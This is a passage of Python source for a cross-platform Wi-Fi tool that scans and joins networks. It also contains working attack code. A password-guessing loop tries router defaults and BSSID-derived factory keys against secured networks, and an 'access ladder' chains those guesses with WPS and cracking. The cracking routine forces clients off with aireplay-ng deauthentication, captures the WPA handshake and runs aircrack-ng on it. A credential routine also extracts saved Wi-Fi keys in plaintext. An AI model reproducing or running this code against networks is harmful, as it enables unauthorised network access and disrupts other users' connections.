                if result is None:
                    continue
                try:
                    level = int(result.level)
                except (TypeError, ValueError):
                    level = -100
                try:
                    freq = int(result.frequency)
                except (TypeError, ValueError):
                    freq = 0
                raw_ssid = getattr(result, "SSID", "") or ""
                raw_bssid = getattr(result, "BSSID", "") or ""
                raw_caps = getattr(result, "capabilities", "") or ""
                mhz = _freq_to_mhz(freq)
                rows.append({
                    "ssid": str(raw_ssid) or "<hidden>",
                    "bssid": str(raw_bssid).lower(),
                    "signal": max(0, min(100, 2 * (level + 100))),
                    "rssi": level,
                    "security": self._classify(str(raw_caps)),
                    "channel": _freq_to_channel(mhz) or (str(mhz) if mhz else ""),
                    "frequency": mhz,
                    "band": _freq_to_band(mhz),
                })
        except EngineError:
            raise
        except Exception as exc:  # noqa: BLE001
            raise EngineError("WifiManager scan failed: %s" % exc) from exc

        if not rows:
            raise EngineError(
                "WifiManager returned 0 networks. Ensure Wi-Fi and Location are "
                "turned ON and Location permission is granted."
            )
        return rows

    def _parse_termux(self, out: str) -> list[dict[str, Any]]:
        try:
            payload = json.loads(out)
        except json.JSONDecodeError as exc:
            raise EngineError("termux-wifi-scaninfo returned invalid JSON") from exc
        rows = []
        for ap in payload:
            try:
                level = int(_pick(ap, "level", "RSSI", "rssi", default=-100))
            except (TypeError, ValueError):
                level = -100
            rows.append({
                "ssid": _pick(ap, "SSID", "ssid", default="<hidden>"),
                "bssid": str(_pick(ap, "BSSID", "bssid", default="")).lower(),
                "signal": max(0, min(100, 2 * (level + 100))),
                "security": self._classify(
                    str(_pick(ap, "capabilities", "capability", default=""))),
                "channel": str(_pick(ap, "frequency", "freq", default="")),
            })
        return rows

    def _scan_cmd_wifi(self) -> list[dict[str, Any]]:
        code, out = self._run(["rish", "-c", "cmd wifi list-scan-results"],
                              timeout=25)
        if code != 0:
            raise EngineError("Shizuku cmd wifi failed")
        rows = []
        for line in out.splitlines():
            ssid = re.search(r'SSID:\s*"?([^"]*)"?', line)
            bssid = re.search(r"BSSID:\s*([0-9a-fA-F:]{17})", line)
            level = re.search(r"level:\s*(-?\d+)", line)
            if not (ssid and bssid):
                continue
            dbm = int(level.group(1)) if level else -100
            rows.append({
                "ssid": ssid.group(1) or "<hidden>",
                "bssid": bssid.group(1).lower(),
                "signal": max(0, min(100, 2 * (dbm + 100))),
                "security": "WPA2", "channel": "",
            })
        return rows

    def _scan_nmcli(self) -> list[dict[str, Any]]:
        code, out = self._run(
            ["nmcli", "-t", "-f", "SSID,BSSID,SIGNAL,SECURITY", "dev", "wifi", "list"]
        )
        if code != 0:
            raise EngineError("nmcli scan failed")
        rows = []
        for line in out.splitlines():
            parts = re.split(r"(?<!\\):", line)
            if len(parts) < 4:
                continue
            try:
                signal = int(parts[2])
            except ValueError:
                signal = 0
            rows.append({
                "ssid": parts[0].replace("\\:", ":").strip() or "<hidden>",
                "bssid": parts[1].replace("\\:", ":").strip().lower(),
                "signal": signal, "security": self._classify(parts[3]),
                "channel": "",
            })
        return rows

    def _parse_iwlist(self, out: str) -> list[dict[str, Any]]:
        rows, ssid, bssid, signal, security = [], "", "", 0, "OPEN"
        for line in out.splitlines():
            line = line.strip()
            if line.startswith("Cell"):
                if bssid:
                    rows.append({"ssid": ssid or "<hidden>", "bssid": bssid,
                                 "signal": signal, "security": security,
                                 "channel": ""})
                ssid, bssid, signal, security = "", "", 0, "OPEN"
                mac = re.search(r"Address:\s*([0-9A-Fa-f:]{17})", line)
                if mac:
                    bssid = mac.group(1).lower()
            elif line.startswith("ESSID:"):
                ssid = line.split(":", 1)[1].strip('"')
            elif line.startswith("Quality="):
                qual = re.search(r"Quality=(\d+)/(\d+)", line)
                if qual:
                    signal = int(100 * int(qual.group(1))
                                 / max(1, int(qual.group(2))))
            elif "Encryption key:on" in line:
                security = "WPA2"
        if bssid:
            rows.append({"ssid": ssid or "<hidden>", "bssid": bssid,
                         "signal": signal, "security": security, "channel": ""})
        return rows

    def _scan_macos(self) -> list[dict[str, Any]]:
        airport = ("/System/Library/PrivateFrameworks/Apple80211.framework/"
                   "Versions/Current/Resources/airport")
        code, out = self._run([airport, "-s"])
        if code != 0:
            raise EngineError("airport scan failed")
        rows = []
        for line in out.splitlines()[1:]:
            cols = line.split()
            if len(cols) < 5:
                continue
            rows.append({"ssid": cols[0], "bssid": cols[1].lower(),
                         "signal": max(0, min(100, int(cols[2]) + 100)),
                         "security": self._classify(cols[-1]),
                         "channel": cols[3]})
        return rows

    # -- current connection --------------------------------------------------
    def current_connection(self) -> dict[str, Any]:
        if IS_ANDROID and shutil.which("termux-wifi-connectioninfo"):
            code, out = self._run(["termux-wifi-connectioninfo"], timeout=15)
            if code == 0:
                try:
                    data = json.loads(out)
                except json.JSONDecodeError:
                    return {}
                return {"ssid": _pick(data, "ssid", "SSID", default=""),
                        "bssid": str(_pick(data, "bssid", "BSSID", default="")).lower(),
                        "rssi": _pick(data, "rssi", "RSSI", default="")}
        if IS_WINDOWS:
            _, out = self._run(["netsh", "wlan", "show", "interfaces"], timeout=10)
            ssid = re.search(r"^\s*SSID\s*:\s*(.+)$", out, re.MULTILINE)
            bssid = re.search(r"^\s*BSSID\s*:\s*(.+)$", out, re.MULTILINE)
            return {"ssid": ssid.group(1).strip() if ssid else "",
                    "bssid": bssid.group(1).strip().lower() if bssid else ""}
        if IS_MACOS and shutil.which("networksetup"):
            device = self._macos_wifi_device()
            try:
                code, out = self._run(
                    ["networksetup", "-getairportnetwork", device], timeout=10)
            except EngineError:
                return {}
            if code == 0 and ":" in out:
                value = out.split(":", 1)[1].strip()
                if value and "not associated" not in value.lower():
                    return {"ssid": value, "bssid": ""}
        return {}

    # -- credentials ---------------------------------------------------------
    def credentials(self) -> list[dict[str, Any]]:
        if IS_WINDOWS:
            return self._creds_windows()
        if IS_ANDROID:
            return self._creds_android()
        if IS_LINUX:
            return self._creds_linux()
        if IS_MACOS:
            return self._creds_macos()
        raise EngineError("Credential extraction unsupported on %s"
                          % platform.system())

    def connect_to_network(self, ssid: str,
                           password: str | None = None,
                           security: str | None = None) -> dict[str, Any]:
        """Connect to any Wi-Fi network (one-tap connect).

        Windows: creates a WLAN profile via netsh and connects.
        Android: adds + enables the network via WifiManager (no root) or
        falls back to Shizuku's ``cmd wifi connect-network``.
        Linux: ``nmcli dev wifi connect`` (NetworkManager).
        macOS: ``networksetup -setairportnetwork``.
        Pass ``password=None`` for open/OWE networks; for secured networks
        the caller supplies the known password (vault, QR, or typed).
        Returns ``{"ok", "ssid", "message"}``.
        """
        ssid = (ssid or "").strip()
        if not ssid:
            return {"ok": False, "ssid": ssid, "message": "No SSID given"}
        sec = str(security or "").upper()
        if password and sec not in ("OPEN", "OWE"):
            password = str(password)
        if IS_WINDOWS:
            return self._connect_windows(ssid, password, security=security)
        if IS_ANDROID:
            return self._connect_android(ssid, password, security=security)
        if IS_MACOS:
            return self._connect_macos(ssid, password, security=security)
        if IS_LINUX:
            return self._connect_linux(ssid, password, security=security)
        return {
            "ok": False,
            "ssid": ssid,
            "message": "Connect is supported on the Windows and Android builds",
        }

    @staticmethod
    def suggest_passwords(ssid: str, security: str = "WPA2",
                          bssid: str = "") -> list[str]:
        """Return likely passwords for a network, best guesses first.

        Combines router-brand defaults (matched on SSID keywords), offline
        RouterKeygen-style BSSID keygen, SSID-derived variants, and the
        common-password list, de-duplicated and ordered by likelihood. Open
        and OWE networks return an empty list (no password needed).
        """
        ssid_raw = (ssid or "").strip()
        ssid_l = ssid_raw.lower()
        if not ssid_l or str(security).upper() in ("OPEN", "OWE"):
            return []
        out: list[str] = []
        seen: set[str] = set()

        def add(cands: Any) -> None:
            for c in cands:
                c = str(c)
                if c and c not in seen:
                    seen.add(c)
                    out.append(c)

        # Brand defaults whose keyword appears in the SSID come first.
        for brand, defaults in BRAND_DEFAULTS.items():
            if brand in ssid_l:
                add(defaults)
        # Factory-key generators from SSID/BSSID (RouterKeygen algorithms).
        if bssid:
            add(generate_router_keys(ssid_raw, bssid))
        # Human-chosen passphrases often reuse the SSID itself.
        variants = suggest_ssid_passwords(ssid_raw)
        add(variants[:5])
        # Then the general common-password list.
        add(COMMON_PASSWORDS)
        # Remaining SSID variants after the common favourites.
        add(variants[5:])
        return out

    def dictionary_connect(self, ssid: str, security: str = "WPA2",
                           max_tries: int = 12,
                           bssid: str = "") -> dict[str, Any]:
        """Try suggested passwords against a secured network and connect to
        the first one that works.

        Returns the underlying ``connect_to_network`` result plus a
        ``tried`` count and the winning ``password`` when successful.
        """
        ssid = (ssid or "").strip()
        if not ssid:
            return {"ok": False, "ssid": ssid, "message": "No SSID given"}
        if str(security).upper() in ("OPEN", "OWE"):
            return self.connect_to_network(ssid, None, security=security)

        candidates = self.suggest_passwords(
            ssid, security, bssid=bssid)[:max(1, max_tries)]
        tried = 0
        for pw in candidates:
            tried += 1
            result = self.connect_to_network(ssid, pw, security=security)
            if result.get("ok"):
                result["tried"] = tried
                result["password"] = pw
                result["message"] = ("Connected with '%s' after %d attempt%s"
                                     % (pw, tried, "" if tried == 1 else "s"))
                return result
        return {
            "ok": False,
            "ssid": ssid,
            "tried": tried,
            "message": ("Tried %d common passwords without success - the "
                        "network likely uses a custom password" % tried),
        }

    def access_network(self, ssid: str, bssid: str = "",
                       security: str = "WPA2", max_tries: int = 12,
                       allow_wps: bool = True, allow_crack: bool = False,
                       wps_timeout: int = 15,
                       wps_pin: str | None = None) -> dict[str, Any]:
        """Best-effort password-less access ladder for one network.

        Order: vault -> open/OWE -> dictionary keygen/defaults -> WPS
        (push-button or PIN) -> optional external cracking tools. Returns
        the winning result plus an ``attempts`` log for every strategy tried.
        """
        ssid = (ssid or "").strip()
        if not ssid:
            return {"ok": False, "ssid": ssid, "method": "",
                    "message": "No SSID given", "attempts": []}
        sec = str(security or "WPA2").upper()
        attempts: list[dict[str, Any]] = []

        def finished(method: str, result: dict[str, Any],
                     password: str = "") -> dict[str, Any]:
            out = dict(result)
            out["ok"] = True
            out["ssid"] = ssid
            out["method"] = method
            out["password"] = str(password or out.get("password") or "")
            out["attempts"] = attempts
            return out

        def record(method: str, result: dict[str, Any]) -> None:
            attempts.append({
                "method": method,
                "ok": bool(result.get("ok")),
                "message": str(result.get("message") or result.get("status") or ""),
            })

        # 1. Credentials already known locally (vault, QR, platform store).
        saved = self.lookup_saved_credential(ssid, bssid=bssid)
        saved_pw = str((saved or {}).get("password") or "")
        if (saved and saved_pw and not saved_pw.startswith("(")
                and (saved or {}).get("status") != "ENCRYPTED"):
            pw_arg = None if sec in ("OPEN", "OWE") else saved_pw
            res = self.connect_to_network(ssid, pw_arg, security=sec)
            record("vault", res)
            if res.get("ok"):
                return finished("vault", res, saved_pw)

        # 2. Open or OWE (Enhanced Open) needs no password at all.
        if sec in ("OPEN", "OWE"):
            res = self.connect_to_network(ssid, None, security=sec)
            record(sec.lower(), res)
            if res.get("ok"):
                return finished(sec.lower(), res)
            return {
                "ok": False, "ssid": ssid, "method": sec.lower(),
                "password": "", "attempts": attempts,
                "message": str(res.get("message") or
                               "Could not join %s network" % sec),
            }

        # 3. Default/keygen/dictionary guesses.
        dic = self.dictionary_connect(ssid, sec, max_tries=max_tries,
                                      bssid=bssid)
        record("dictionary", dic)
        if dic.get("ok"):
            return finished("dictionary", dic, str(dic.get("password") or ""))

        # 4. WPS push-button or PIN (no password entry).
        if allow_wps:
            wps = self.connect_wps(ssid, pin=wps_pin, bssid=bssid,
                                   timeout=wps_timeout)
            record("wps", wps)
            if wps.get("ok"):
                return finished("wps", wps, str(wps.get("password") or ""))

        # 5. Optional external handshake/PMKID cracking tools.
        if allow_crack:
            crack = self.crack_network(ssid, bssid=bssid, security=sec)
            record("crack", crack)
            if crack.get("ok"):
                return finished("crack", crack,
                                str(crack.get("password") or ""))

        return {
            "ok": False,
            "ssid": ssid,
            "method": "",
            "password": "",
            "attempts": attempts,
            "message": ("All password-less strategies failed for %s. Last "
                        "step: %s" % (
                            ssid,
                            str(attempts[-1].get("message") if attempts else ""))),
        }

    # -- external cracking-tool orchestration (Linux monitor mode) -----------
    @staticmethod
    def crack_tools() -> dict[str, bool]:
        return {
            tool: bool(shutil.which(tool))
            for tool in ("aircrack-ng", "airodump-ng", "aireplay-ng",
                         "airmon-ng", "reaver", "wash", "hashcat",
                         "hcxdumptool", "hcxpcapngtool")
        }

    @staticmethod
    def _parse_aircrack_key(output: str) -> str:
        match = re.search(r"KEY FOUND!\s*\[\s*(.+?)\s*\]", output or "")
        return match.group(1) if match else ""

    def _make_crack_wordlist(self, ssid: str, bssid: str = "") -> str:
        candidates = self.suggest_passwords(ssid or "", "WPA2", bssid=bssid)
        fd, path = tempfile.mkstemp(prefix="fwfe1_wordlist_", suffix=".txt")
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            for pw in candidates:
                fh.write(str(pw) + "\n")
        return path

    def crack_network(self, ssid: str = "", bssid: str = "",
                      security: str = "WPA2", interface: str = "",
                      wordlist: str = "", timeout: int = 120) -> dict[str, Any]:
        """Capture a WPA handshake with aircrack-ng and crack it offline.

        Requires Linux + monitor mode capable Wi-Fi + aircrack-ng package.
        This is an optional extension: when tools are missing the result is
        a clean ``status: no_tools`` payload instead of an exception.
        """
        tools = self.crack_tools()
        if not IS_LINUX:
            return {
                "ok": False,
                "status": "unsupported",
                "tools": tools,
                "message": ("Handshake/PMKID capture needs Linux monitor-mode "
                            "tools (aircrack-ng suite)."),
            }
        required = ("aircrack-ng", "airodump-ng", "aireplay-ng", "airmon-ng")
        missing = [tool for tool in required if not tools.get(tool)]
        if missing:
            return {
                "ok": False,
                "status": "no_tools",
                "tools": tools,
                "message": ("Missing cracking tools: %s"
                            % ", ".join(missing)),
            }
        mac = _clean_mac(bssid)
        if len(mac) != 12:
            return {"ok": False, "status": "no_bssid", "tools": tools,
                    "message": "A BSSID is required for handshake targeting."}
        formatted = ":".join(mac[i:i + 2] for i in range(0, 12, 2)).lower()
        iface = interface or self._default_wireless_interface()
        if not iface:
            return {"ok": False, "status": "no_interface", "tools": tools,
                    "message": "No wireless interface found for monitor mode."}
        created_wordlist = False
        if wordlist and os.path.isfile(wordlist):
            wordlist_path = wordlist
        else:
            wordlist_path = self._make_crack_wordlist(ssid, bssid)
            created_wordlist = True
        temp_dir = tempfile.mkdtemp(prefix="fwfe1_crack_",
                                    dir=tempfile.gettempdir())
        prefix = os.path.join(temp_dir, "capture")
        mon = iface
        proc: subprocess.Popen | None = None
        try:
            try:
                _, out = self._run(["airmon-ng", "start", iface], timeout=20)
                m = re.search(r"monitor mode enabled on\s+(\S+)", out)
                if m:
                    mon = m.group(1).strip()
            except EngineError:
                pass
            try:
                proc = subprocess.Popen(
                    ["airodump-ng", "--bssid", formatted, "-w", prefix, mon],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    creationflags=CREATE_NO_WINDOW,
                )
            except OSError as exc:
                return {"ok": False, "status": "error",
                        "message": "airodump-ng failed to start: %s" % exc}
            time.sleep(3)
            try:
                self._run(["aireplay-ng", "--deauth", "5", "-a", formatted,
                           mon], timeout=20)
            except EngineError:
                pass
            deadline = time.time() + max(10, int(timeout))
            cap = ""
            while time.time() < deadline:
                try:
                    names = os.listdir(temp_dir)
                except OSError:
                    names = []
                for name in names:
                    if name.endswith((".cap", ".pcapng")):
                        full = os.path.join(temp_dir, name)
                        try:
                            if os.path.getsize(full) > 0:
                                cap = full
                                break
                        except OSError:
                            continue
                if cap:
                    break
                time.sleep(1)
            try:
                if proc.poll() is None:
                    proc.terminate()
                proc.wait(timeout=5)
            except Exception:  # noqa: BLE001
                try:
                    proc.kill()
                except Exception:  # noqa: BLE001
                    pass
            if not cap:
                return {
                    "ok": False,
                    "status": "capture_failed",
                    "message": ("No handshake/PMKID capture appeared within "
                                "%ds." % timeout),
                }
            code, out = self._run(
                ["aircrack-ng", "-w", wordlist_path, "-b", formatted, cap],
                timeout=max(60, int(timeout)))
            key = self._parse_aircrack_key(out)
            if key:
                return {
                    "ok": True,
                    "status": "cracked",
                    "password": key,
                    "method": "crack",
                    "message": "Recovered WPA key from the captured handshake",
                }
            return {
                "ok": False,
                "status": "not_cracked",
                "message": ("Handshake captured, but no wordlist password "
                            "matched."),
            }
        finally:
            if proc is not None and proc.poll() is None:
                try:
                    proc.terminate()
                except Exception:  # noqa: BLE001
                    pass
            shutil.rmtree(temp_dir, ignore_errors=True)
            if mon != iface:
                try:
                    self._run(["airmon-ng", "stop", mon], timeout=15)
                except EngineError:
                    pass
            if created_wordlist:
                try:
                    os.remove(wordlist_path)
                except OSError:
                    pass

    def _connect_windows(self, ssid: str, password: str | None,
                         security: str | None = None) -> dict[str, Any]:
        xml = self._windows_profile_xml(ssid, password, security)
        fd, path = tempfile.mkstemp(suffix=".xml", prefix="fwfe1_profile_")
        try:
            with os.fdopen(fd, "w", encoding="utf-8") as fh:
                fh.write(xml)
            code, out = self._run(["netsh", "wlan", "add", "profile",
                                   "filename=%s" % path], timeout=15)
            if code != 0:
                return {"ok": False, "ssid": ssid,
                        "message": "Profile add failed: %s" % out.strip()[:160]}
            code, out = self._run(
                ["netsh", "wlan", "connect", 'name="%s"' % ssid], timeout=20)
            if code != 0:
                return {"ok": False, "ssid": ssid,
                        "message": "Connect failed: %s" % out.strip()[:160]}
            return {
                "ok": True,
                "ssid": ssid,
                "message": ("Connected to %s - password stored in the WLAN "
                            "profile and retrievable" % ssid),
            }
        finally:
            try:
                os.remove(path)
            except OSError:
                pass

    def _connect_android(self, ssid: str, password: str | None,
                         security: str | None = None) -> dict[str, Any]:
        sec = str(security or "").upper()
        if not self._jnius_ok():
            shizuku = self._connect_android_shizuku(ssid, password, sec)
            if shizuku is not None:
                return shizuku
            return {"ok": False, "ssid": ssid, "message": "pyjnius unavailable"}
        activity = self._get_android_activity()
        if activity is None:
            shizuku = self._connect_android_shizuku(ssid, password, sec)
            if shizuku is not None:
                return shizuku
            return {"ok": False, "ssid": ssid, "message": "No Android activity"}
        try:
            from jnius import autoclass  # noqa: PLC0415
            WifiConfiguration = autoclass("android.net.wifi.WifiConfiguration")
            wifi = activity.getSystemService("wifi")
            config = WifiConfiguration()
            config.SSID = '"%s"' % ssid
            if password:
                config.preSharedKey = '"%s"' % password
            elif sec == "OWE":
                try:
                    key_mgmt = autoclass(
                        "android.net.wifi.WifiConfiguration$KeyMgmt")
                    config.allowedKeyManagement.clear()
                    config.allowedKeyManagement.put(int(key_mgmt.OWE), True)
                except Exception:  # noqa: BLE001
                    pass
            network_id = wifi.addNetwork(config)
            if network_id is None or int(network_id) < 0:
                return {"ok": False, "ssid": ssid,
                        "message": "addNetwork rejected the configuration"}
            wifi.enableNetwork(int(network_id), True)
            wifi.saveConfiguration()
            return {"ok": True, "ssid": ssid,
                    "message": "Connected to %s" % ssid}
        except Exception as exc:  # noqa: BLE001
            return {"ok": False, "ssid": ssid, "message": str(exc)[:160]}

    def _connect_android_shizuku(self, ssid: str, password: str | None,
                                 security: str = "") -> dict[str, Any] | None:
        """Connect via Shizuku (``rish -c 'cmd wifi connect-network ...'``)."""
        rish = shutil.which("rish")
        if not rish:
            return None
        sec = (security or "").upper()
        if sec == "OWE":
            mode = "owe"
        elif sec == "WPA3":
            mode = "wpa3"
        elif password:
            mode = "wpa2"
        elif sec == "OPEN" or not password:
            mode = "open"
        else:
            mode = "wpa2"
        quoted_ssid = ssid.replace("'", "'\\''")
        command = "cmd wifi connect-network '%s' %s" % (quoted_ssid, mode)
        if password and mode in ("wpa2", "wpa3"):
            quoted_pw = str(password).replace("'", "'\\''")
            command += " '%s'" % quoted_pw
        try:
            code, out = self._run([rish, "-c", command], timeout=30)
        except EngineError as exc:
            return {"ok": False, "ssid": ssid, "message": str(exc)[:160]}
        text = out.strip()
        ok = code == 0 and "failed" not in text.lower()
        return {
            "ok": ok,
            "ssid": ssid,
            "message": (text[:160] or ("Connected to %s via Shizuku" % ssid))
            if ok else (text[:160] or "Shizuku cmd wifi connect failed"),
        }

    def _connect_linux(self, ssid: str, password: str | None,
                       security: str | None = None) -> dict[str, Any]:
        """Connect with NetworkManager (nmcli). Open/OWE need no password."""
        if not shutil.which("nmcli"):
            return {
                "ok": False,
                "ssid": ssid,
                "message": ("nmcli not found. Install NetworkManager to connect "
                            "on Linux; connect is built in on the Windows and "
                            "Android builds."),
            }
        sec = str(security or "").upper()
        cmd = ["nmcli", "dev", "wifi", "connect", ssid]
        if password and sec not in ("OPEN", "OWE"):
            cmd += ["password", str(password)]
        try:
            code, out = self._run(cmd, timeout=45)
        except EngineError as exc:
            return {"ok": False, "ssid": ssid, "message": str(exc)[:160]}
        if code != 0:
            return {"ok": False, "ssid": ssid,
                    "message": (out.strip()[:160] or "nmcli connect failed")}
        return {
            "ok": True,
            "ssid": ssid,
            "message": ("Connected to %s via NetworkManager" % ssid),
        }

    def _connect_macos(self, ssid: str, password: str | None,
                       security: str | None = None) -> dict[str, Any]:
        """Connect with macOS ``networksetup`` (no password for open/OWE)."""
        if not shutil.which("networksetup"):
            return {
                "ok": False,
                "ssid": ssid,
                "message": "networksetup unavailable on this macOS host",
            }
        device = self._macos_wifi_device()
        sec = str(security or "").upper()
        cmd = ["networksetup", "-setairportnetwork", device, ssid]
        if password and sec not in ("OPEN", "OWE"):
            cmd.append(str(password))
        try:
            code, out = self._run(cmd, timeout=45)
        except EngineError as exc:
            return {"ok": False, "ssid": ssid, "message": str(exc)[:160]}
        text = out.strip()
        ok = code == 0 and "failed" not in text.lower()
        return {
            "ok": ok,
            "ssid": ssid,
            "message": text[:160] if text else (
                "Connected to %s via networksetup" % ssid if ok
                else "networksetup could not connect"),
        }

    @staticmethod
    def _macos_wifi_device() -> str:
        try:
            code, out = WiFiEngine._run_static(
                ["networksetup", "-listallhardwareports"], timeout=10)
        except Exception:  # noqa: BLE001
            code, out = 1, ""
        if code == 0:
            blocks = out.split("\n\n")
            for block in blocks:
                if "Wi-Fi" in block or "AirPort" in block:
                    m = re.search(r"Device:\s*(\S+)", block)
                    if m:
                        return m.group(1)
        return "en0"

    @staticmethod
    def _run_static(cmd: list[str], timeout: int = 20) -> tuple[int, str]:
        try:
            proc = subprocess.run(
                cmd, capture_output=True, timeout=timeout, check=False,
                creationflags=CREATE_NO_WINDOW,
            )
        except Exception as exc:  # noqa: BLE001
            raise EngineError("Cannot run %s: %s" % (cmd[0], exc)) from exc
        raw = (proc.stdout or b"") + (proc.stderr or b"")
        return proc.returncode, WiFiEngine._decode(raw)

    def connect_wps(self, ssid: str = "", pin: str | None = None,
                    bssid: str = "", timeout: int = 45) -> dict[str, Any]:
        """Connect with WPS (push-button or PIN) - no Wi-Fi password needed.

        Linux: ``wpa_cli wps_pbc`` / ``wpa_cli wps_pin`` then poll status.
        Android/Termux (Shizuku): ``cmd wifi start-wps-pbc|start-wps-pin``.
        Windows: returns unsupported guidance (WLAN API has no WPS verb).
        """
        if IS_ANDROID:
            return self._connect_wps_android(pin)
        if IS_LINUX:
            return self._connect_wps_linux(ssid, pin, bssid, timeout)
        if IS_WINDOWS:
            return {
                "ok": False,
                "status": "unsupported",
                "ssid": ssid,
                "message": ("Windows WLAN API has no WPS verb. Press the "
                            "router's WPS button, then connect, or use a "
                            "Linux/Android host for WPS PBC/PIN."),
            }
        if IS_MACOS:
            return {
                "ok": False,
                "status": "unsupported",
                "ssid": ssid,
                "message": "WPS PBC/PIN is driven through wpa_cli on Linux or "
                           "cmd wifi on Android/Termux.",
            }
        return {
            "ok": False,
            "status": "unsupported",
            "ssid": ssid,
            "message": "WPS is supported on Linux and Android/Termux hosts.",
        }

    def _connect_wps_linux(self, ssid: str, pin: str | None,
                           bssid: str, timeout: int = 45) -> dict[str, Any]:
        wpa_cli = shutil.which("wpa_cli")
        if not wpa_cli:
            return {
                "ok": False,
                "status": "unsupported",
                "ssid": ssid,
                "message": "WPS needs wpa_cli (install wpasupplicant).",
            }
        interface = self._default_wireless_interface() or "wlan0"
        base = [wpa_cli, "-i", interface]
        if pin:
            target = _clean_mac(bssid)
            if len(target) == 12:
                target = ":".join(target[i:i + 2]
                                  for i in range(0, 12, 2)).lower()
            else:
                target = "any"
            cmd = base + ["wps_pin", target, str(pin)]
            mode = "wps_pin"
        else:
            cmd = base + ["wps_pbc"]
            mode = "wps_pbc"
        try:
            code, out = self._run(cmd, timeout=15)
        except EngineError as exc:
            return {"ok": False, "status": "error", "ssid": ssid,
                    "message": str(exc)[:160]}
        if code != 0 or "FAIL" in out.upper():
            return {
                "ok": False,
                "status": "error",
                "ssid": ssid,
                "message": (out.strip()[:160] or "wpa_cli rejected the WPS command"),
            }
        deadline = time.time() + max(0, int(timeout))
        status = {}
        while True:
            remaining = deadline - time.time()
            if remaining < 0:
                break
            try:
                _, stat_out = self._run(base + ["status"], timeout=10)
            except EngineError:
                stat_out = ""
            status = self._parse_wpa_cli_status(stat_out)
            if status.get("wpa_state") == "COMPLETED":
                break
            if timeout <= 0:
                break
            time.sleep(min(1.0, max(0.05, remaining)))
        connected = status.get("wpa_state") == "COMPLETED"
        password = ""
        connected_ssid = status.get("ssid") or ssid
        if connected:
            try:
                net_id = str(status.get("id") or "0")
                _, psk_out = self._run(base + ["get_network", net_id, "psk"],
                                       timeout=10)
                psk = psk_out.strip()
                if psk and "FAIL" not in psk.upper():
                    password = psk
            except EngineError:
                pass
        return {
            "ok": connected,
            "status": "connected" if connected else "pending_or_failed",
            "ssid": connected_ssid,
            "password": password,
            "method": mode,
            "message": ("Connected via WPS %s" % ("push button" if mode == "wps_pbc"
                                                  else "PIN"))
            if connected else
            ("WPS %s triggered; press the router WPS button if not already "
             "done, then check Wi-Fi" % ("push button" if mode == "wps_pbc"
                                          else "PIN")),
        }

    def _connect_wps_android(self, pin: str | None) -> dict[str, Any]:
        rish = shutil.which("rish")
        if not rish:
            return {
                "ok": False,
                "status": "unsupported",
                "message": ("WPS on Android/Termux needs Shizuku (rish) and "
                            "Android 11+ cmd wifi support."),
            }
        command = "cmd wifi " + (
            "start-wps-pin %s" % pin if pin else "start-wps-pbc")
        try:
            code, out = self._run([rish, "-c", command], timeout=20)
        except EngineError as exc:
            return {"ok": False, "status": "error", "message": str(exc)[:160]}
        return {
            "ok": code == 0,
            "status": "connected" if code == 0 else "error",
            "method": "wps_pin" if pin else "wps_pbc",
            "message": (out.strip()[:160] or "WPS command sent"),
        }

    @staticmethod
    def _parse_wpa_cli_status(output: str) -> dict[str, str]:
        info: dict[str, str] = {}
        for line in (output or "").splitlines():
            if "=" in line:
                key, _, value = line.partition("=")
                info[key.strip()] = value.strip()
        ssid = info.get("ssid", "")
        if ssid.startswith('"') and ssid.endswith('"'):
            info["ssid"] = ssid[1:-1]
        return info

    def _default_wireless_interface(self) -> str | None:
        """Best-effort wireless interface discovery (Linux/Android)."""
        try:
            if shutil.which("iw"):
                _, out = self._run(["iw", "dev"], timeout=5)
                m = re.search(r"Interface\s+(\S+)", out)
                if m:
                    return m.group(1)
        except EngineError:
            pass
        try:
            if shutil.which("nmcli"):
                _, out = self._run(
                    ["nmcli", "-t", "-f", "DEVICE,TYPE", "device"], timeout=5)
                for line in out.splitlines():
                    dev, _, kind = line.partition(":")
                    if kind.strip() == "wifi" and dev.strip():
                        return dev.strip()
        except EngineError:
            pass
        return None

    @staticmethod
    def _windows_profile_xml(ssid: str, password: str | None,
                             security: str | None = None) -> str:
        """Build a minimal WLAN profile XML for netsh (open, OWE, WPA2/WPA3)."""
        def esc(text: str) -> str:
            return (text.replace("&", "&amp;").replace("<", "&lt;")
                        .replace(">", "&gt;"))

        sec = str(security or "").upper()
        if password:
            auth = "WPA3SAE" if sec == "WPA3" else "WPA2PSK"
            security_xml = (
                "<security>"
                "<authentication>%s</authentication>"
                "<encryption>AES</encryption>"
                "<keyMaterial>%s</keyMaterial>"
                "</security>" % (auth, esc(password))
            )
        elif sec == "OWE":
            security_xml = (
                "<security>"
                "<authentication>OWE</authentication>"
                "<encryption>AES</encryption>"
                "</security>"
            )
        else:
            security_xml = (
                "<security>"
                "<authentication>open</authentication>"
                "<encryption>none</encryption>"
                "</security>"
            )
        return (
            '<?xml version="1.0"?>'
            '<WLANProfile xmlns="http://www.microsoft.com/networking/'
            'WLAN/profile/v1">'
            "<name>%s</name>"
            "<SSIDConfig><SSID><name>%s</name></SSID></SSIDConfig>"
            "%s"
            "</WLANProfile>" % (esc(ssid), esc(ssid), security_xml)
        )

    def _creds_windows(self) -> list[dict[str, Any]]:
        if not self.is_admin():
            raise PrivilegeRequired(
                "Plaintext keys need elevation. Use RESTART AS ADMIN, then retry."
            )
        try:
            api = WlanApi()
        except EngineError:
            return self._creds_windows_netsh()
        results: list[dict[str, Any]] = []
        try:
            for interface in api.interfaces():
                for name in api.profiles(interface.InterfaceGuid):
                    try:
                        xml = api.profile_xml(interface.InterfaceGuid, name)
                    except EngineError:
                        continue
                    key = re.search(r"<keyMaterial>(.*?)</keyMaterial>", xml,
                                    re.DOTALL)
                    auth = re.search(r"<authentication>(.*?)</authentication>", xml)
                    results.append({
                        "ssid": name,
                        "password": key.group(1) if key else "(no key)",
                        "security": self._classify(
                            auth.group(1) if auth else "OPEN"),
                    })
        finally:
            api.close()
        if not results:
            return self._creds_windows_netsh()
        return sorted(results, key=lambda r: r["ssid"].lower())

    def _creds_windows_netsh(self) -> list[dict[str, Any]]:
        """Fallback credential source: parse netsh wlan output.

        Used when the WLAN API is unavailable or returns nothing, so saved
        passwords are still revealed where the ctypes bindings misbehave.
        """
        try:
            _, out = self._run(["netsh", "wlan", "show", "profiles"], timeout=15)
        except EngineError as exc:
            raise EngineError("WLAN API and netsh both failed: %s" % exc) from exc
        results: list[dict[str, Any]] = []
        for name in self._parse_netsh_profile_list(out):
            try:
                _, detail = self._run(
